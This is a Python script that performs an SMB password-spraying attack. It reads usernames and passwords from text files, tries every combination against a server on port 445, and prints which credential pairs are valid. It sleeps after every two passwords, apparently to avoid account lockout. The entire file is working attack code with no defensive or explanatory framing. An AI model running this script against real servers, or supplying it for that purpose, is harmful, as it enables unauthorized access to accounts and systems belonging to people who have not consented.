import os
from smb.SMBConnection import SMBConnection
from dotenv import load_dotenv
from time import sleep

def authenticate_smb(server, username, password, domain=""):
    smb_connection = SMBConnection(username, password, 'python_script', server, domain=domain, use_ntlm_v2=True, is_direct_tcp=True)
    try:
        smb_connection.connect(server, 445)
        # TODO do a check that also can differentiate between anon and normal login
        shares = smb_connection.listShares()
        print("VALID:", username + ":" + password)
    except Exception as e:
        if str(e) == "SMB connection not authenticated":
            print("INVALID:", username + ":" + password)
        else:
            print("Error:", e)
    finally:
        if smb_connection:
            smb_connection.close()

if __name__ == "__main__":
    load_dotenv()
    smb_server = os.getenv("SMB_SERVER")

    attempts = 2
    delay = 10
    count = 0
    smb_userfile = "users.txt"
    smb_passwordfile = "passwords.txt"
    with open(smb_passwordfile, "r") as passwords:
        for password in passwords:
            if count == attempts:
                sleep(delay)
                count = 0
            count += 1
            with open(smb_userfile, "r") as users:
                for user in users:
                    authenticate_smb(smb_server, user.strip(), password.strip())